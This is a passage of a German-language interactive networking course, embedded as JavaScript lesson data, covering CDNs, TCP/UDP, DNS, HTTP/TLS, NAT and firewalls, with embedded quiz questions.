<p>Latenz ist durch die Lichtgeschwindigkeit begrenzt. Ein <strong>Content Delivery Network</strong> hält Kopien von Inhalten auf Servern in Hunderten Städten. Per <strong>Anycast</strong> oder DNS-Steuerung landest du beim nächsten <em>Edge</em>. Hat er die Datei im Cache (ein <em>Hit</em>), ist die Antwort in wenigen Millisekunden da. Bei einem <em>Miss</em> holt der Edge sie einmal vom <strong>Origin</strong> und bedient danach alle.</p>
${t("Der Header <code>Cache-Control</code> sagt Caches, wie lange eine Antwort wiederverwendet werden darf. <code>max-age=31536000, immutable</code> auf Dateien mit Fingerabdruck wie <code>app.3f9a.js</code> lässt Browser und CDNs sie ein Jahr behalten.")}

${e("Consistent Hashing: Server hinzufügen, ohne alles neu zu mischen",`
<p>Mit naivem Hashing (<code>server = hash(key) % N</code>) ändert ein zusätzlicher Server <code>N</code> und ordnet fast jeden Schlüssel neu zu – überall werden die Caches auf einen Schlag kalt. <strong>Consistent Hashing</strong> setzt Server und Schlüssel auf einen Ring; jeder Schlüssel geht zum nächsten Server im Uhrzeigersinn. Ein Server mehr oder weniger verschiebt nur die Schlüssel in seinem Abschnitt, etwa 1/N davon. <em>Virtuelle Knoten</em> (viele Punkte pro Server) gleichen die Last aus. Diese Idee steckt in CDNs, verteilten Caches und Datenbanken wie Cassandra und DynamoDB.</p>`)}
${e("Health Checks, Failover und die „Thundering Herd“",`
<p>LBs prüfen Backends (etwa <code>GET /healthz</code> alle 2 s) und nehmen eines nach N Fehlschlägen heraus. Sorgfalt zählt: Fragen Health Checks eine gemeinsame Datenbank ab und wird diese langsam, fällt <em>jeder</em> Server gleichzeitig durch, und der LB erklärt die ganze Flotte für tot. Läuft ein Cache ab, können Tausende Anfragen gleichzeitig den Origin treffen (eine <strong>Thundering Herd</strong>). Request Coalescing, zufällig gestreute Ablaufzeiten und „veraltet ausliefern, während neu geladen wird“ glätten das.</p>`)}
${e("Globaler Verkehr: DNS, Anycast und BGP im Zusammenspiel",`
<p>Eine Anfrage an einen globalen Dienst wird dreimal gesteuert: <strong>GeoDNS</strong> oder <strong>Anycast</strong> wählt eine Region, ein L4-LB im Rechenzentrum verteilt Flows per ECMP und Consistent Hashing auf Maschinen, und ein L7-Proxy leitet die HTTP-Anfrage zum richtigen Microservice. Fällt eine ganze Region aus, verlagern DNS- oder BGP-Ankündigungen die Nutzer innerhalb von Sekunden bis Minuten.</p>`)}
`,checks:[{after:"one-server",q:"Womit verbinden sich Clients vor einer Gruppe von Servern?",a:["Mit der eigenen IP jedes Servers","Mit einer virtuellen IP des Load Balancers","Mit dem DNS-Server"],c:1,why:"Der Load Balancer hat eine Adresse und wählt einen gesunden Server dahinter."},{after:"algorithms",q:"Welcher Algorithmus schickt denselben Client immer zum selben Server?",a:["Round Robin","Least Connections","Hash (IP oder Cookie)"],c:2,why:"Ein Hash über den Client ergibt „Sticky Sessions“."},{after:"l4-l7",q:"Was kann nur ein Layer-7-Load-Balancer?",a:["Nach URL-Pfad verteilen","Nach Port weiterleiten","TCP weiterleiten"],c:0,why:"Er versteht HTTP und kann /api und /images an verschiedene Gruppen schicken."},{after:"cdn",q:"Warum macht ein CDN Websites schneller?",a:["Kopien liegen nahe beim Nutzer, das Licht reist kürzer","Es komprimiert das Internet","Es überspringt DNS"],c:0,why:"Die Latenz hängt an der Entfernung; ein naher Edge-Server antwortet in Millisekunden."}],quiz:[{q:"Ein Backend wird deutlich langsamer. Welches Verfahren passt sich automatisch an?",a:["Round Robin","Least Connections","IP-Hash","Zufall"],c:1,why:"Ein langsamer Server sammelt offene Anfragen an, also schickt Least Connections ihm weniger neue."},{q:"Was löst ein CDN-Cache-„Miss“ aus?",a:["Eine Fehlerseite","Der Edge holt den Inhalt vom Origin","Eine DNS-Abfrage","Einen TCP-Reset"],c:1,why:"Bei einem Miss holt der Edge das Objekt vom Origin, speichert es und liefert es aus."},{q:"Was kann /api und /images an verschiedene Server-Pools leiten?",a:["Ein L4-Loadbalancer","Ein L7-Loadbalancer","Ein Switch","ARP"],c:1,why:"Nur ein L7-Loadbalancer (versteht HTTP) kann den URL-Pfad lesen."}]},{id:"tcp-udp",level:"core",icon:"🤝",color:"#8b7bff",minutes:14,title:"TCP & UDP",summary:"Ports, der Drei-Wege-Handshake, Zuverlässigkeit, Fluss- und Staukontrolle.",body:`
<h2 id="ports">Ports: welches Programm?</h2>
<p>IP bringt Daten zur richtigen <em>Maschine</em>. Die Transportschicht bringt sie zum richtigen <em>Programm</em> – mit <strong>Portnummern</strong> (0–65535). Ein Webserver lauscht auf 443, SSH auf 22, DNS auf 53. Dein Browser nutzt auf seiner Seite einen zufälligen hohen <strong>ephemeren Port</strong>. Eine Verbindung ist durch das <strong>5-Tupel</strong> bestimmt: Protokoll, Quell-IP, Quellport, Ziel-IP, Zielport.</p>

<h2 id="udp-vs-tcp">UDP vs. TCP</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th></th><th>UDP</th><th>TCP</th></tr>
<tr><td>Verbindung</td><td>Keine – einfach senden</td><td>Erst Handshake</td></tr>
<tr><td>Zuverlässigkeit</td><td>Best Effort; Verlust, Duplikate oder Umsortierung möglich</td><td>Jedes Byte kommt einmal und in Reihenfolge an</td></tr>
<tr><td>Header</td><td>8 Byte</td><td>20–60 Byte</td></tr>
<tr><td>Fluss-/Staukontrolle</td><td>Nein</td><td>Ja</td></tr>
<tr><td>Genutzt von</td><td>DNS, Spiele, VoIP, Videocalls, QUIC</td><td>Web (HTTP/1.1, 2), E-Mail, SSH, Dateiübertragung</td></tr>
</table></div>
${n("UDP ist quer durch den Raum rufen: schnell, ohne Vorbereitung, aber wer ein Wort verpasst, hat Pech. TCP ist ein Telefonat, bei dem du nach jedem Satz „alles angekommen?“ fragst und Verpasstes wiederholst.")}

<h2 id="handshake">Der Drei-Wege-Handshake & zuverlässige Zustellung</h2>
<p>TCP nummeriert jedes Byte mit einer <strong>Sequenznummer</strong>. Bevor Daten fließen, einigen sich beide Seiten per Handshake auf Startnummern: <strong>SYN → SYN-ACK → ACK</strong>. Der Empfänger bestätigt erhaltene Daten; kommt ein ACK nicht vor Ablauf eines Timers, sendet der Sender <strong>erneut</strong>. Dreh den Paketverlust hoch und sieh, wie TCP sich erholt.</p>
<div data-widget="tcp"></div>

<h2 id="windows">Flusskontrolle & Sliding Windows</h2>
<p>Nach jedem Segment auf ein ACK zu warten, wäre auf langen Wegen quälend langsam. TCP hält ein <strong>Fenster</strong> von Segmenten gleichzeitig unterwegs. Der Empfänger meldet, wie viel Puffer er hat (<strong>rwnd</strong>, Flusskontrolle), und der Sender begrenzt sich zusätzlich mit einem <strong>Staufenster</strong> (<strong>cwnd</strong>), um das Netz nicht zu überlasten.</p>

${e("Staukontrolle: Slow Start, AIMD, CUBIC und BBR",`
<p>TCP tastet sich an die verfügbare Bandbreite heran:</p>
<ol>
<li><strong>Slow Start</strong>: cwnd beginnt klein (heute 10 Segmente) und <em>verdoppelt</em> sich jede RTT – exponentielles Wachstum.</li>
<li>Am Slow-Start-Schwellwert wechselt es zu <strong>Congestion Avoidance</strong>: etwa +1 Segment pro RTT (additive Erhöhung).</li>
<li>Bei Verlust wird cwnd <strong>multiplikativ verringert</strong> (halbiert). Das ist <strong>AIMD</strong> – und es sorgt dafür, dass viele Flows einen fairen Anteil bekommen.</li>
</ol>
<div data-widget="cwnd"></div>
<p>Linux nutzt standardmäßig <strong>CUBIC</strong>, das cwnd als kubische Funktion der Zeit seit dem letzten Verlust wachsen lässt, um dicke Leitungen schnell zu füllen. Googles <strong>BBR</strong> modelliert dagegen Engpass-Bandbreite und RTT des Weges und hält Warteschlangen kurz – Verlust ist nicht das Hauptsignal für Stau.</p>`)}
${e("Verbindungen schließen, TIME_WAIT und der TCP-Zustandsautomat",`
<p>Das Schließen braucht vier Segmente, weil jede Richtung einzeln beendet wird: <strong>FIN → ACK</strong>, dann <strong>FIN → ACK</strong> in die andere Richtung. Die Seite, die zuerst schließt, geht für 2×MSL (oft 60 s) in <strong>TIME_WAIT</strong>, damit verirrte alte Segmente keine neue Verbindung mit demselben 5-Tupel stören. Stark ausgelastete Proxys mit Tausenden kurzer Verbindungen können dadurch ephemere Ports aufbrauchen.</p>
<pre class="code">CLOSED → SYN_SENT → ESTABLISHED → FIN_WAIT_1 → FIN_WAIT_2 → TIME_WAIT → CLOSED   <span class="c"># Client</span>
LISTEN → SYN_RCVD → ESTABLISHED → CLOSE_WAIT → LAST_ACK → CLOSED                 <span class="c"># Server</span></pre>
<p>Ein <strong>RST</strong>-Segment bricht eine Verbindung sofort ab – das bekommt man, wenn man sich mit einem geschlossenen Port verbindet.</p>`)}
${e("QUIC: TCPs Nachfolger auf UDP",`
<p>TCP hat <strong>Head-of-Line-Blocking</strong>: Ein verlorenes Segment hält alle Daten dahinter auf, selbst für unabhängige HTTP/2-Streams. Und sein Handshake plus TLS kostet 2–3 Rundreisen. <strong>QUIC</strong> läuft über UDP, verschlüsselt fast alles (auch Transport-Header), multiplext unabhängige Streams, sodass Verlust in einem die anderen nicht blockiert, und verbindet Transport- und TLS-1.3-Handshake zu 1 RTT (0-RTT bei Wiederaufnahme). Verbindungen überleben IP-Wechsel (WLAN → 4G) dank Connection-IDs. HTTP/3 ist HTTP über QUIC.</p>`)}
`,checks:[{after:"ports",q:"Was bringt Daten zum richtigen Programm auf einem Rechner?",a:["Die IP-Adresse","Die Portnummer","Die MAC-Adresse"],c:1,why:"IP findet den Rechner, der Port das Programm (443 Web, 22 SSH)."},{after:"udp-vs-tcp",q:"Welches Protokoll hat keinen Handshake und keine Zustellgarantie?",a:["UDP","TCP","Beide"],c:0,why:"UDP sendet einfach; um Zuverlässigkeit kümmert sich, falls nötig, die Anwendung."},{after:"handshake",q:"Was macht TCP, wenn ein ACK nicht rechtzeitig kommt?",a:["Bricht die Verbindung ab","Sendet die Daten erneut","Wechselt zu UDP"],c:1,why:"Nach dem Timeout sendet der Sender die unbestätigten Daten erneut."},{after:"windows",q:"Wer bestimmt rwnd, das Fenster der Flusskontrolle?",a:["Der Empfänger, nach seinem freien Puffer","Der Sender","Die Router unterwegs"],c:0,why:"Der Empfänger meldet, wie viel er aufnehmen kann; cwnd ist die eigene Grenze des Senders fürs Netz."}],quiz:[{q:"In welcher Reihenfolge läuft der TCP-Handshake?",a:["ACK, SYN, SYN-ACK","SYN, SYN-ACK, ACK","SYN, ACK, FIN","HELLO, OK, GO"],c:1,why:"Der Client sendet SYN, der Server antwortet SYN-ACK, der Client bestätigt mit ACK."},{q:"Warum bevorzugen Onlinespiele oft UDP?",a:["Es ist verschlüsselt","Alte Daten sind nutzlos – Warten auf Neusendungen erzeugt Lag","Es hat größere Pakete","Router bevorzugen es"],c:1,why:"Ein Positions-Update von vor 200 ms ist wertlos; besser gleich das nächste nehmen, als auf eine Neusendung zu warten."},{q:"Was passiert bei der TCP-Staukontrolle (klassisches Reno) mit cwnd bei Paketverlust?",a:["Es verdoppelt sich","Es wird ungefähr halbiert","Es bleibt gleich","Es wird auf rwnd gesetzt"],c:1,why:"AIMD: additive Erhöhung, multiplikative Verringerung – cwnd wird bei Verlust gekürzt (halbiert)."}]},{id:"dns",level:"apps",icon:"📇",color:"#ffd166",minutes:10,title:"DNS: das Telefonbuch des Internets",summary:"Wie Namen über eine Hierarchie von Servern und Caches zu IP-Adressen werden.",body:`
<h2 id="why-dns">Warum es DNS gibt</h2>
<p>Menschen merken sich <code>wikipedia.org</code>; Router brauchen <code>185.15.58.224</code>. Das <strong>Domain Name System</strong> ist eine verteilte, hierarchische Datenbank, die Namen in Adressen übersetzt (und vieles mehr). Es ist so zentral, dass „es ist immer DNS“ ein Running Gag unter Ingenieuren ist.</p>

<h2 id="hierarchy">Die Hierarchie</h2>
<p>Namen liest man von rechts nach links: die unsichtbare Wurzel <code>.</code>, dann eine <strong>Top-Level-Domain</strong> (<code>org</code>), dann die Domain (<code>wikipedia</code>), dann optionale Subdomains (<code>de</code>). Jede Ebene <strong>delegiert</strong> die Zuständigkeit an die nächste. Kein Server weiß alles – aber jeder weiß, wen man als Nächstes fragt.</p>

<h2 id="resolution">Auflösung Schritt für Schritt</h2>
<p>Dein Gerät fragt einen <strong>rekursiven Resolver</strong> (den deines Providers oder <code>1.1.1.1</code>/<code>8.8.8.8</code>). Ist die Antwort nicht im Cache, geht der Resolver den Baum entlang: Root → TLD → autoritativer Server. Geh es unten Schritt für Schritt durch – und dann noch einmal, um den Cache zu sehen.</p>
<div data-widget="dns"></div>
${n("Der Resolver ist ein Bibliothekar. Fragst du nach „de.wikipedia.org“, geht er zum Hauptkatalog (Root) – „schau in der .org-Abteilung“ –, dann zum .org-Regal – „Wikipedia hat einen eigenen Raum“ –, und in Wikipedias Raum steht schließlich das genaue Buch. Fragt das nächste Mal jemand, weiß der Bibliothekar es auswendig.")}

<h2 id="records">Eintragstypen</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Typ</th><th>Bedeutung</th><th>Beispiel</th></tr>
<tr><td>A</td><td>IPv4-Adresse</td><td><code>example.com → 93.184.215.14</code></td></tr>
<tr><td>AAAA</td><td>IPv6-Adresse</td><td><code>example.com → 2606:2800:21f:cb07::1</code></td></tr>
<tr><td>CNAME</td><td>Alias auf einen anderen Namen</td><td><code>www → example.com</code></td></tr>
<tr><td>MX</td><td>Mailserver der Domain</td><td><code>10 mail.example.com</code></td></tr>
<tr><td>NS</td><td>Autoritative Nameserver</td><td><code>a.iana-servers.net</code></td></tr>
<tr><td>TXT</td><td>Freitext (SPF, Verifizierung)</td><td><code>"v=spf1 -all"</code></td></tr>
</table></div>
<p>Jeder Eintrag hat eine <strong>TTL</strong> – wie viele Sekunden Resolver ihn cachen dürfen. Niedrige TTLs erlauben schnelle Änderungen; hohe TTLs bedeuten weniger Anfragen.</p>
<pre class="code"><span class="k">$</span> dig +short example.com A
93.184.215.14
<span class="k">$</span> dig +trace example.com   <span class="c"># die ganze Delegationskette ansehen</span></pre>
<p>Wenn DNS kaputt ist, spiel <a href="#/play/dnsdet">DNS-Detektiv</a> – sieben echte Störungen zum Lösen.</p>

${e("DNS-Sicherheit: Spoofing, DNSSEC, DoH und DoT",`
<p>Klassisches DNS ist unverschlüsseltes UDP auf Port 53: Jeder auf dem Weg kann deine Anfragen lesen, und ein Angreifer, der die 16-Bit-Anfrage-ID und den Quellport errät, kann eine gefälschte Antwort einschleusen (<strong>Cache Poisoning</strong>; der Kaminsky-Angriff 2008 machte das praktikabel, bis Quellport-Zufall eingeführt wurde).</p>
<ul>
<li><strong>DNSSEC</strong> fügt Signaturen hinzu: Jede Zone signiert ihre Einträge, und Eltern bürgen für die Schlüssel ihrer Kinder (DS-Einträge) – eine Vertrauenskette bis zur Root. Das liefert <em>Integrität</em>, keine Vertraulichkeit.</li>
<li><strong>DoT</strong> (DNS over TLS, Port 853) und <strong>DoH</strong> (DNS over HTTPS, Port 443) verschlüsseln die Anfrage zwischen dir und dem Resolver – <em>Vertraulichkeit</em> im lokalen Netz.</li>
</ul>`)}
${e("Wie CDNs dich per DNS zum nächsten Server schicken",`
<p>Löst du einen Namen auf, den ein CDN bedient, schaut der autoritative Server auf den Standort des Resolvers (oder den <strong>EDNS-Client-Subnet</strong>-Hinweis) und antwortet mit der IP eines nahen Edge-Servers. Oft zeigt ein CNAME von <code>www.shop.com</code> auf etwas wie <code>shop.cdn-anbieter.net</code>, damit das CDN die Antwort steuert. Mit kurzen TTLs lässt sich Verkehr so in Sekunden von überlasteten oder ausgefallenen Standorten weglenken.</p>`)}
`,checks:[{after:"why-dns",q:"Was macht DNS hauptsächlich?",a:["Websites verschlüsseln","Namen in IP-Adressen übersetzen","IP-Adressen vergeben"],c:1,why:"Menschen merken sich Namen, Router brauchen Adressen. (Adressen vergibt DHCP.)"},{after:"hierarchy",q:"Welcher Teil von en.wikipedia.org ist die Top-Level-Domain?",a:["en","wikipedia","org"],c:2,why:"Namen liest man von rechts nach links: Root, dann .org, dann wikipedia, dann en."},{after:"resolution",q:"Wer geht für dich den Baum Root → TLD → autoritativ ab?",a:["Der rekursive Resolver","Dein Browser","Der Webserver"],c:0,why:"Dein Gerät fragt einen Resolver (z. B. 1.1.1.1), der die Arbeit macht und das Ergebnis speichert."},{after:"records",q:"Welcher Eintrag sagt, wohin E-Mails einer Domain gehen?",a:["A","MX","CNAME"],c:1,why:"MX = Mail Exchanger."}],quiz:[{q:"Welcher Eintrag bildet einen Namen auf eine IPv6-Adresse ab?",a:["A","AAAA","MX","PTR"],c:1,why:"AAAA-Einträge („Quad-A“) enthalten 128-Bit-IPv6-Adressen."},{q:"Wen fragt ein rekursiver Resolver bei leerem Cache zuerst?",a:["Den autoritativen Server","Einen Root-Server","Den TLD-Server","Deinen Browser"],c:1,why:"Root-Server verweisen auf die richtigen TLD-Server, die auf die autoritativen verweisen."},{q:"Was steuert die TTL eines DNS-Eintrags?",a:["Wie viele Hops die Antwort nehmen darf","Wie lange sie gecacht werden darf","Ihre Priorität","Ihre Verschlüsselung"],c:1,why:"Die TTL eines Eintrags ist die Anzahl Sekunden, die Resolver die Antwort cachen dürfen."}]},{id:"http-tls",level:"apps",icon:"🔐",color:"#4cc9ff",minutes:12,title:"HTTP & TLS",summary:"Was beim Laden einer Seite passiert: Anfragen, Antworten und Verschlüsselung.",body:`
<h2 id="http">HTTP: Anfragen und Antworten</h2>
<p><strong>HTTP</strong> ist die Sprache des Webs. Ein Client sendet eine <strong>Anfrage</strong> (Methode, Pfad, Header, optional ein Body); der Server liefert eine <strong>Antwort</strong> (Statuscode, Header, Body). In HTTP/1.1 ist das reiner Text, man kann es also lesen. Bau unten eine Anfrage und sieh, was der Server zurückschickt.</p>
<div data-widget="http"></div>
<h3>Statuscodes auf einen Blick</h3>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Bereich</th><th>Bedeutung</th><th>Klassiker</th></tr>
<tr><td>1xx</td><td>Information</td><td>101 Switching Protocols</td></tr>
<tr><td>2xx</td><td>Erfolg</td><td>200 OK, 201 Created, 204 No Content</td></tr>
<tr><td>3xx</td><td>Umleitung</td><td>301 Moved Permanently, 304 Not Modified</td></tr>
<tr><td>4xx</td><td>Fehler beim Client</td><td>400, 401 Unauthorized, 403 Forbidden, 404 Not Found, 429 Too Many Requests</td></tr>
<tr><td>5xx</td><td>Fehler beim Server</td><td>500, 502 Bad Gateway, 503 Unavailable</td></tr>
</table></div>

<h2 id="page-load">Alles, was passiert, wenn du Enter drückst</h2>
<ol>
<li><strong>DNS</strong> löst den Hostnamen in eine IP auf.</li>
<li><strong>TCP</strong>-Handshake zu Port 443 (oder ein QUIC-Handshake über UDP).</li>
<li><strong>TLS</strong>-Handshake: Schlüssel aushandeln, das Zertifikat des Servers prüfen.</li>
<li><strong>HTTP</strong>-Anfrage für die Seite; das HTML in der Antwort verweist auf CSS, JS, Bilder …</li>
<li>Der Browser nutzt die Verbindung weiter (HTTP/2-Multiplexing), um den Rest zu laden, und rendert dann.</li>
</ol>
<p>In 3D erleben: <a href="#/play/journey">Reise eines Klicks</a>.</p>

<h2 id="tls">TLS: das S in HTTPS</h2>
<p><strong>TLS</strong> gibt drei Garantien: <strong>Vertraulichkeit</strong> (niemand kann mitlesen), <strong>Integrität</strong> (niemand kann unbemerkt ändern) und <strong>Authentizität</strong> (du sprichst mit dem echten Server). Geh einen TLS-1.3-Handshake durch:</p>
<div data-widget="tls"></div>
${n("Diffie-Hellman ist wie Farbe mischen: Du und ich behalten je eine geheime Farbe, tauschen öffentlich „gemeinsames Gelb + mein Geheimnis“-Mischungen aus und mischen dann jeweils unser eigenes Geheimnis in die Mischung des anderen. Wir landen bei derselben Endfarbe – aber ein Lauscher, der nur die Mischungen gesehen hat, kann sie nicht wieder entmischen.")}

${e("Zertifikate und die Vertrauenskette",`
<p>Ein Zertifikat verbindet einen öffentlichen Schlüssel mit einem Domainnamen, signiert von einer <strong>Zertifizierungsstelle</strong> (CA). Dein Browser bringt rund 150 vertrauenswürdige Root-CAs mit. Ein Server sendet sein <em>Leaf</em>-Zertifikat plus <em>Zwischenzertifikate</em>; der Browser prüft jede Signatur bis zu einer vertrauenswürdigen Root, ob der Name passt und ob nichts abgelaufen oder widerrufen ist.</p>
<pre class="code">ISRG Root X1           <span class="c"># Root, im Vertrauensspeicher von OS/Browser</span>
 └─ R11                <span class="c"># Zwischen-CA</span>
     └─ example.org    <span class="c"># Leaf: öffentlicher Schlüssel + Namen + Gültigkeit</span></pre>
<p><strong>Certificate Transparency</strong>-Logs machen jedes ausgestellte Zertifikat öffentlich, sodass Fehlausstellungen auffallen. Let’s Encrypt machte Zertifikate kostenlos und automatisch (ACME) – ein großer Grund, warum der meiste Webverkehr heute verschlüsselt ist.</p>`)}
${e("HTTP/1.1 vs. HTTP/2 vs. HTTP/3",`
<div class="tbl-wrap"><table class="tbl">
<tr><th></th><th>HTTP/1.1</th><th>HTTP/2</th><th>HTTP/3</th></tr>
<tr><td>Format</td><td>Text</td><td>Binäre Frames</td><td>Binäre Frames</td></tr>
<tr><td>Transport</td><td>TCP</td><td>TCP</td><td>QUIC (UDP)</td></tr>
<tr><td>Parallele Anfragen</td><td>~6 Verbindungen pro Host</td><td>Viele Streams auf einer Verbindung</td><td>Unabhängige Streams, kein TCP-HOL-Blocking</td></tr>
<tr><td>Header-Kompression</td><td>Nein</td><td>HPACK</td><td>QPACK</td></tr>
</table></div>`)}
${e("Forward Secrecy: warum mitgeschnittener Verkehr sicher bleibt",`
<p>Beim alten RSA-Schlüsseltausch verschlüsselte der Browser den Sitzungsschlüssel mit dem Langzeitschlüssel des Servers. Wer diesen Schlüssel Jahre später stahl, konnte jede mitgeschnittene Sitzung entschlüsseln. TLS 1.3 <em>verlangt</em> <strong>ephemeres Diffie-Hellman</strong> (ECDHE): frische Schlüssel pro Verbindung, danach weggeworfen. Wird der Zertifikatsschlüssel später kompromittiert, verrät das nichts über vergangene Sitzungen – das ist <strong>Forward Secrecy</strong>.</p>`)}
`,checks:[{after:"http",q:"Welcher Bereich von Statuscodes bedeutet, dass der Server versagt hat?",a:["2xx","4xx","5xx"],c:2,why:"4xx = der Client hat etwas Falsches angefragt, 5xx = der Server hat ein Problem."},{after:"page-load",q:"Was passiert zuerst, wenn du eine Website öffnest?",a:["DNS-Abfrage","TLS-Handshake","HTTP-Anfrage"],c:0,why:"Bevor irgendetwas eine Verbindung aufbauen kann, muss der Name zur IP-Adresse werden."},{after:"tls",q:"Was sieht der Lauscher im Farben-Bild von Diffie-Hellman?",a:["Beide geheimen Farben","Nur die Mischungen, die sich nicht entmischen lassen","Die Endfarbe"],c:1,why:"Beide Seiten kommen zum selben Schlüssel, ohne ihn je zu senden."}],quiz:[{q:"Was bedeutet HTTP 404?",a:["Server abgestürzt","Nicht gefunden","Verboten","Dauerhaft verschoben"],c:1,why:"4xx sind Client-Fehler; 404 heißt, die Ressource existiert auf dem Server nicht."},{q:"Welche TLS-Eigenschaft sorgt dafür, dass du mit dem echten Server sprichst?",a:["Vertraulichkeit","Integrität","Authentizität","Kompression"],c:2,why:"Die Zertifikatskette weist die Identität des Servers nach."},{q:"Worüber läuft HTTP/3?",a:["TCP","QUIC über UDP","SCTP","Rohes IP"],c:1,why:"HTTP/3 bildet HTTP auf QUIC ab, das über UDP läuft."}]},{id:"nat-firewalls",level:"apps",icon:"🛡️",color:"#ff5470",minutes:11,title:"NAT, Firewalls & Sicherheit",summary:"Eine öffentliche IP teilen, Verkehr filtern und Netze verteidigen.",body:`
<h2 id="nat">NAT: viele Geräte, eine öffentliche IP</h2>
<p>Bei dir zu Hause gibt es Dutzende Geräte, aber dein Provider gibt dir <em>eine</em> öffentliche IPv4. <strong>NAT</strong> (Network Address Translation – genauer <strong>PAT</strong> / NAPT) auf deinem Router schreibt die private Quell-<code>IP:Port</code> ausgehender Pakete auf seine öffentliche IP und einen eindeutigen Port um und merkt sich die Zuordnung, damit Antworten zurückübersetzt werden können.</p>
<div data-widget="nat"></div>
${t("Ein Nebeneffekt: Unaufgeforderte eingehende Verbindungen haben keine Zuordnung und werden verworfen. NAT ist nicht als Sicherheitsfunktion gedacht, wirkt aber ein bisschen wie eine Firewall – und deshalb braucht ein Spieleserver zu Hause <strong>Portweiterleitung</strong>.")}

<h2 id="firewalls">Firewalls</h2>
<p>Eine <strong>Firewall</strong> entscheidet, welcher Verkehr erlaubt ist. Regeln prüfen Felder wie Quelle, Ziel, Protokoll und Port und werden <strong>von oben nach unten ausgewertet – die erste passende gewinnt</strong>. Eine gute Richtlinie endet mit „alles andere verweigern“ (<strong>Default Deny</strong>). <strong>Zustandsbehaftete</strong> Firewalls verfolgen Verbindungen, sodass Antworten auf von dir gestarteten Verkehr automatisch erlaubt sind.</p>
<p>Schreib Regeln, die den Testverkehr unten richtig behandeln – Web rein, Angreifer raus. Danach: <a href="#/play/defender">Firewall Defender</a> in 3D.</p>
<div data-widget="firewall"></div>

<h2 id="threats">Häufige Bedrohungen</h2>
<ul>
<li><strong>Mitlesen</strong> unverschlüsselten Verkehrs → TLS/VPNs nutzen.</li>
<li><strong>Spoofing</strong> (gefälschte Quell-IPs, ARP-/DNS-Vergiftung) → Prüfung, DNSSEC, DAI.</li>
<li><strong>DDoS</strong> – Fluten von vielen Rechnern → Scrubbing-Dienste, Anycast, Ratenbegrenzung.</li>
<li><strong>Portscans</strong>, um offene Dienste zu finden → Unnötiges schließen, Default Deny.</li>
<li><strong>Laterale Bewegung</strong>, nachdem ein Gerät kompromittiert ist → Segmentierung (VLANs, Zero Trust).</li>
</ul>

${e("NAT-Typen und NAT-Traversal (STUN, TURN, ICE)",`
<p>Videocalls wollen direkte Peer-to-Peer-Verbindungen, aber beide Seiten sitzen oft hinter NAT. Über einen <strong>STUN</strong>-Server erfährt jede Seite ihre öffentliche <code>IP:Port</code>-Zuordnung; die Peers tauschen diese Kandidaten aus (per <strong>ICE</strong>) und versuchen, „Löcher zu stanzen“, indem sie gleichzeitig aneinander senden. Bei strengem <em>symmetrischem</em> NAT (eine andere Zuordnung pro Ziel) scheitert das, und der Verkehr läuft stattdessen über einen <strong>TURN</strong>-Server. Das ist die Technik unter WebRTC.</p>`)}
${e("Zero Trust: Burg und Graben vergessen",`
<p>Das klassische Modell vertraute allem innerhalb der Perimeter-Firewall. War ein Angreifer einmal drin (Phishing, ein verwundbarer Drucker), konnte er sich frei bewegen. <strong>Zero Trust</strong> geht davon aus, dass das Netz feindlich ist: Jede Anfrage wird anhand von Benutzeridentität, Gerätezustand und Kontext authentifiziert und autorisiert – egal, woher sie kommt. Mikrosegmentierung begrenzt, was ein einzelner Rechner erreicht, und VPN-lose Zugangs-Proxys ersetzen „im Netz sein“ als Berechtigung.</p>`)}
${e("VPNs: Tunnel mit Verschlüsselung",`
<p>Ein VPN kapselt deine Pakete in verschlüsselte Pakete an einen VPN-Server. <strong>IPsec</strong> arbeitet auf Schicht 3 und ist bei Site-to-Site verbreitet. <strong>WireGuard</strong> ist ein modernes, minimales Design (~4 000 Zeilen) mit Curve25519, ChaCha20-Poly1305 und UDP. Für das lokale Netz sieht aller Verkehr wie ein einziger verschlüsselter UDP-Strom zum VPN-Server aus. Mehr in der Lektion <a href="#/learn/vpn">VPNs & WireGuard</a>.</p>`)}
`,checks:[{after:"nat",q:"Warum werden unaufgeforderte eingehende Verbindungen hinter NAT verworfen?",a:["NAT verschlüsselt sie","Es gibt keinen Eintrag, für welches Gerät sie sind","Der Provider blockt sie"],c:1,why:"Nur von dir gestarteter Verkehr erzeugt einen Eintrag; deshalb brauchen Server zu Hause Portweiterleitung."},{after:"firewalls",q:"Womit sollte eine gute Firewall-Regelliste enden?",a:["Alles andere verweigern","Alles andere erlauben","Mit nichts"],c:0,why:"Default Deny: Alles, was nicht ausdrücklich erlaubt ist, wird blockiert."},{after:"threats",q:"Was bremst die Ausbreitung, nachdem ein Gerät gehackt wurde?",a:["Ein schnellerer Router","Portscans","Segmentierung (VLANs, Zero Trust)"],c:2,why:"Wenn das Kamera-VLAN die Server nicht erreicht, bleibt eine gehackte Kamera ein kleines Problem."}],quiz:[{q:"Was ändert PAT/NAPT in ausgehenden Paketen?",a:["Nur die Ziel-IP","Quell-IP und Quellport","Die TTL","Nur die MAC-Adresse"],c:1,why:"Es schreibt die private Quell-IP:Port auf die öffentliche IP und einen eindeutigen Port um und merkt sich die Zuordnung."},{q:"Firewall-Regeln werden üblicherweise ausgewertet …",a:["Zufällig","Von unten nach oben","Von oben nach unten, die erste passende gewinnt","Alle gleichzeitig, die Mehrheit gewinnt"],c:2,why:"Die Reihenfolge zählt: Die erste passende Regel entscheidet – deshalb steht Default Deny am Ende."},{q:"Welche Technik leitet WebRTC-Medien weiter, wenn Hole Punching scheitert?",a:["STUN","TURN","DHCP","ARP"],c:1,why:"TURN-Server leiten den Verkehr weiter, wenn kein direkter Peer-to-Peer-Weg möglich ist."}]},{id:"ip-addresses",level:"core",icon:"🔢",color:"#4cc9ff",minutes:10,title:"IP-Adressen & Binär",summary:"IPv4 in Binär, Netz- und Hostanteil, private Bereiche und ein Blick auf IPv6.",body:`
<h2 id="what-ip">Was ist eine IP-Adresse?</h2>
<p>Eine <strong>IPv4-Adresse</strong> ist eine 32-Bit-Zahl, die eine Netzwerkschnittstelle identifiziert. Man schreibt sie als vier <strong>Oktette</strong> (je 8 Bit) in Dezimal, getrennt durch Punkte: <code>192.168.1.42</code>. Jedes Oktett reicht von 0 bis 255, weil 8 Bit bis 2⁸ − 1 = 255 zählen.</p>
<p>Schalte die Bits unten um und sieh, wie sich die Adresse ändert. Jedes Bit ist eine Zweierpotenz wert: 128, 64, 32, 16, 8, 4, 2, 1.</p>
<div data-widget="bits"></div>

<h2 id="net-host">Netzanteil und Hostanteil</h2>
